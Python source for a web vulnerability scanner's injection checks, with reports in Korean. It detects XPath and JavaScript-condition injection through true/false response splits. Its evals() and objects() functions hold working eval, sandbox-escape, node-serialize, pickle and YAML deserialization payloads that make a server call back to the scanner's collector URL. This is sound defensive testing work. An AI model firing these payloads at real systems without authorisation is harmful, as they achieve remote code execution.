"""Values that something other than SQL or a shell takes as code: XPath, JavaScript conditions, eval,
and formats that build objects. The proof is a steady true/false split, or a request to our collector."""

import base64
import json
import re
import secrets

from .engine import COLLECTOR, clone, norm
from .injection import base_ok, cut, shown, steady

XPATH_ERRORS = re.compile(r"XPathException|XPathEvalError|XPathExpressionException|XPathError|XPath parse error|"
                          r"SimpleXMLElement::xpath|DOMXPath::|xmlXPath\w*|System\.Xml\.XPath|Invalid XPath", re.IGNORECASE)
OBJECT_ERRORS = re.compile(r"unserialize\(\)[^\n]{0,40}(?:error|offset)|java\.io\.(?:StreamCorrupted|InvalidClass|"
                           r"OptionalData)\w*|_pickle\.UnpicklingError|UnpicklingError|yaml\.constructor\.ConstructorError",
                           re.IGNORECASE)


def split(scan, r, p, shapes, yes, no, junk):
    """The first of SHAPES whose YES and NO conditions always differ in the same way. W in a condition is a
    new word every time: a page that only repeats our value then never looks the same twice."""
    me, v = scan.me(), str(r.value(p))

    def ask(shape_and_condition):
        shape, condition = shape_and_condition
        value = shape.replace("COND", condition.replace("W", "rp" + secrets.token_hex(3))).replace("V", v, 1)
        a = r.send(scan.client, me, p, value)
        return (a.status, norm(a.text, value, v)), a, value

    for shape in shapes:
        true, false = (shape, yes), (shape, no)
        first, a, good = ask(true)
        other, _, bad = ask(false)
        if first == other or a.status not in range(200, 400):
            continue
        # in turns, so that a page that changes by itself does not look like an answer
        if any(ask(true)[0] != first or ask(false)[0] != other for _ in range(2)):
            continue
        # the same words spelled wrong must not count as true
        if ask((shape, junk))[0] != first and steady(lambda x: ask(x)[0], [(true, first), (false, other)]):
            return good, bad, a
    return None


def xpath(scan, r, p):
    if not base_ok(scan, r):
        return
    where, me, v = scan.where(r, p), scan.me(), str(r.value(p))
    scan.reach("xpath", r, where)
    if XPATH_ERRORS.search(r.send(scan.client, me, p, v).text):
        return
    a = r.send(scan.client, me, p, v + "'\"")
    m = XPATH_ERRORS.search(a.text)
    if m and not XPATH_ERRORS.search(r.send(scan.client, me, p, v + "rp").text):
        scan.found("xpath", where, f"값 끝에 따옴표를 붙이면 XML 조회식 오류 \"{m.group(0)[:60]}\"가 나오고, 글자만 붙이면 "
                   "나오지 않았습니다.", r.show(p, v + "'\"", session=me), cut(a.text, m.group(0)))
        return
    # no database knows this function, so an answer means XPath
    shapes = ("V' or COND or 'a'='b", 'V" or COND or "a"="b', "V') or COND or ('a'='b", "V or COND")
    hit = split(scan, r, p, shapes, "string-length(normalize-space(' W '))=8", "string-length(normalize-space(' W '))=9",
                "string-length(normalizespace(' W '))=8")
    if hit:
        scan.found("xpath", where, f"XML 조회식에만 있는 함수로 만든 참 `{hit[0]}`과 거짓 `{hit[1]}`의 결과가 "
                   "번갈아 세 번 보내도 똑같이 갈렸습니다.", r.show(p, hit[0], session=me), shown(hit[2]))


def script_condition(scan, r, p):
    """MongoDB's $where and similar filters run JavaScript."""
    if not base_ok(scan, r):
        return
    where = scan.where(r, p)
    scan.reach("nosqli", r, where)
    shapes = ("V' || COND || 'a'=='b", 'V" || COND || "a"=="b', "V || COND", "V' && COND && 'a'=='a")
    hit = split(scan, r, p, shapes, "typeof 'W'=='string'", "typeof 'W'=='number'", "typeoff 'W'=='string'")
    if hit:
        scan.found("nosqli", where, f"자바스크립트로만 계산되는 참 `{hit[0]}`과 거짓 `{hit[1]}`의 결과가 번갈아 세 번 보내도 "
                   "똑같이 갈렸습니다.", r.show(p, hit[0], session=scan.me()), shown(hit[2]),
                   title="입력값이 자바스크립트 조회 조건으로 실행됨")


CODE_NAMES = re.compile(r"code|script|expr|formula|eval|snippet|lambda|(^|_)(func|function|rule|filter|condition)$", re.IGNORECASE)


def evals(url):
    js = f"(typeof require!='undefined'?require:process.mainModule.require)('http').get('{url}')"
    py = f"__import__('urllib.request').request.urlopen('{url}')"
    php = f"file_get_contents('{url}')"
    # a program that runs it in a closed room: every object there still leads to the function maker outside
    out = f"this.constructor.constructor('return process')().mainModule.require('http').get('{url}')"
    return [js, out, f"'+{js}+'", f'"+{js}+"', py, f"'+str({py})+'", php, f"'.{php}.'", f'".{php}."', f"{php};//",
            f"def rp(a={py}): pass"]  # a check that only defines the function already runs its defaults


def objects(url):
    """(format, bytes): each fetches URL when it is turned into an object."""
    node = json.dumps({"rp": f"_$$ND_FUNC$$_function(){{require('http').get('{url}')}}()"})
    return [("node-serialize", node.encode()),
            ("pickle", f"curllib.request\nurlopen\n(S'{url}'\ntR.".encode()),
            ("YAML(Python)", f"!!python/object/apply:urllib.request.urlopen ['{url}']".encode()),
            ("YAML(Java)", ("!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader "
                            f"[[!!java.net.URL [\"{url}\"]]]]").encode())]


def waiting(scan, check, where, proof, show):
    """An address whose first visit is the proof. SHOW(address) is the request for the report."""
    t = scan.token(check, where, proof, "")
    url = f"{COLLECTOR}/{t}"
    scan.pending[t] = (*scan.pending[t][:3], show(url), "")
    return url


def code(scan, r, p):
    """Each shape has its own address, so the report shows the one that worked."""
    if not base_ok(scan, r):
        return
    where, me = scan.where(r, p), scan.me()
    scan.reach("code-exec", r, where)
    for i in range(len(evals(""))):
        url = waiting(scan, "code-exec", where, "입력값에 넣은 코드가 서버에서 실행되어 수신 서버로 요청을 보냈습니다.",
                      lambda u, i=i: r.show(p, evals(u)[i], session=me))
        r.send(scan.client, me, p, evals(url)[i])


def build(scan, r, p):
    if not base_ok(scan, r):
        return
    where, me, v = scan.where(r, p), scan.me(), str(r.value(p))
    scan.reach("deserialization", r, where)
    forms = [(kind, enc) for kind in range(4) for enc in ("raw", "base64")]

    def value(url, kind, enc):
        data = objects(url)[kind][1]
        return (base64.b64encode(data) if enc == "base64" else data).decode()

    for kind, enc in forms:
        name = objects("")[kind][0]
        url = waiting(scan, "deserialization", where, f"{name} 형식으로 만든 값을 넣자 서버가 그 안의 함수를 실행해 수신 서버로 "
                      "요청을 보냈습니다.", lambda u, k=kind, e=enc: r.show(p, value(u, k, e), session=me))
        r.send(scan.client, me, p, value(url, kind, enc))
    for bad in ('O:8:"stdClass":1:{', "rO0ABXNy", "gASVBAAAAAAAAACMAnJw"):  # each cut short on purpose
        a = r.send(scan.client, me, p, bad)
        m = OBJECT_ERRORS.search(a.text)
        if m and not OBJECT_ERRORS.search(r.send(scan.client, me, p, v).text):
            scan.found("deserialization", where, f"중간에 끊긴 객체 값을 넣자 객체를 복원하다 난 오류 \"{m.group(0)[:60]}\"가 "
                       "나왔습니다. 코드 실행까지 이어지는지는 확인하지 않았습니다.",
                       r.show(p, bad, session=me), cut(a.text, m.group(0)), "medium")
            return


def files(scan, r):
    """The same objects as uploaded files."""
    if not r.writes or scan.baseline(r).status in (0, 401, 403, 404, 405):
        return
    where, me = f"{r.key} [파일:{', '.join(r.files)}]", scan.me()
    scan.mark("deserialization", where)
    for kind, names in enumerate((("rp.json",), ("rp.pkl",), ("rp.yaml", "rp.yml"), ("rp.yaml",))):
        for name in names:
            def shaped(url, kind=kind, name=name):
                q = clone(r, r.body or {})
                q.files = {k: (name, "application/octet-stream", objects(url)[kind][1]) for k in r.files}
                return q
            url = waiting(scan, "deserialization", where, f"올린 {objects('')[kind][0]} 파일을 읽으면서 서버가 그 안의 함수를 "
                          "실행해 수신 서버로 요청을 보냈습니다.", lambda u, s=shaped: s(u).show(session=me))
            shaped(url).send(scan.client, me)


def run(scan):
    points = [(r, p) for r, p in scan.points() if scan.baseline(r).status not in (401, 402, 403, 405)]
    if "write" not in scan.deny:  # few of them, so before the many inputs
        scan.pool(files, [r for r in scan.safe() if r.files][:20])
    for fn in (xpath, script_condition, code, build):
        scan.pool(fn, [x for x in points if fn is not code or not CODE_NAMES.search(x[1][1])])  # those had their turn
    scan.collect()
    tidy(scan)


def tidy(scan):
    """A condition or a delay written for SQL also works on an XPath or a program: keep the narrower proof."""
    for check, where in list(scan.findings):
        if check in ("xpath", "code-exec", "cmdi") and ("sqli-error", where) not in scan.findings:
            for other in ("sqli-boolean", "sqli-time"):
                scan.findings.pop((other, where), None)
